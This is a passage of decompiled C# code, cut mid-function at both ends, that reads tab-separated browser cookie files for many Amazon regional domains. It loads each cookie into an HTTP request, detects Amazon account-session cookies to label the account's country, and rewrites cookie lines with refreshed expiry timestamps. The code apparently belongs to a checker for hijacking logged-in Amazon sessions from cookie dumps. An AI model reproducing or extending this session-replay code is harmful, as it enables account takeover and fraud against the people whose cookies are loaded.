														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.de" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.de" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("DE"))
												{
													text2 += "DE ";
												}
												CS$<>8__locals1.country = "DE";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num3 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num3.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.fr" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.fr" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("FR"))
												{
													text2 += "FR ";
												}
												CS$<>8__locals1.country = "FR";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num4 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num4.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.ca" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.ca" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("CA"))
												{
													text2 += "CA ";
												}
												CS$<>8__locals1.country = "CA";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num5 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num5.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.pl" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.pl" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("PL"))
												{
													text2 += "PL ";
												}
												CS$<>8__locals1.country = "PL";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num6 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num6.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.es" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.es" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("ES"))
												{
													text2 += "ES ";
												}
												CS$<>8__locals1.country = "ES";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num7 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num7.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.it" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.it" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("IT"))
												{
													text2 += "IT ";
												}
												CS$<>8__locals1.country = "IT";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num8 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num8.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.co.uk" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.co.uk" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("UK"))
												{
													text2 += "UK ";
												}
												CS$<>8__locals1.country = "UK";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num9 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num9.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.ae" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.ae" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("AE"))
												{
													text2 += "AE ";
												}
												CS$<>8__locals1.country = "AE";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num10 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num10.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.sg" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.sg" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("SG"))
												{
													text2 += "SG ";
												}
												CS$<>8__locals1.country = "SG";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num11 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num11.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.nl" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.nl" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("NL"))
												{
													text2 += "NL ";
												}
												CS$<>8__locals1.country = "NL";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num12 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num12.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.co.jp" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.co.jp" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("JP"))
												{
													text2 += "JP ";
												}
												CS$<>8__locals1.country = "JP";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num13 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num13.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.com.br" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.com.br" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("BR"))
												{
													text2 += "BR ";
												}
												CS$<>8__locals1.country = "BR";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num14 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num14.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.cn" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.cn" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("CN"))
												{
													text2 += "CN ";
												}
												CS$<>8__locals1.country = "CN";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num15 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num15.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.eg" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.eg" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("EG"))
												{
													text2 += "EG ";
												}
												CS$<>8__locals1.country = "EG";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num16 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num16.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.in" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.in" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("IN"))
												{
													text2 += "IN ";
												}
												CS$<>8__locals1.country = "IN";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num17 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num17.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.com.mx" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.com.mx" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("ubid-acb") || text3.Split(new char[]
											{
												'\t'
											})[5].Contains("x-acb")))
											{
												if (!text2.Contains("MX"))
												{
													text2 += "MX ";
												}
												CS$<>8__locals1.country = "MX";
											}
											httpRequest.Cookies.Add(text3.Split(new char[]
											{
												'\t'
											})[5], text3.Split(new char[]
											{
												'\t'
											})[6]);
											if (MainWindow.amazon_t)
											{
												double num18 = this.ConvertToUnixTimestamp(this.timestp);
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													num18.ToString(),
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
											else
											{
												text = string.Concat(new string[]
												{
													text,
													text3.Split(new char[]
													{
														'\t'
													})[0],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[1],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[2],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[3],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[4],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[5],
													"\t",
													text3.Split(new char[]
													{
														'\t'
													})[6],
													"\r\n"
												});
											}
										}
										if (text3.Split(new char[]
										{
											'\t'
										})[0] == ".amazon.sa" && !httpRequest.Cookies.ContainsKey(text3.Split(new char[]
										{
											'\t'
										})[5]))
										{
											if (text3.Split(new char[]
											{
												'\t'
											})[0] == ".amazon.sa" && (text3.Split(new char[]
											{
												'\t'
											})[5].Contains("at-acb") || text3.Split(new char[]
											{
												'\t'
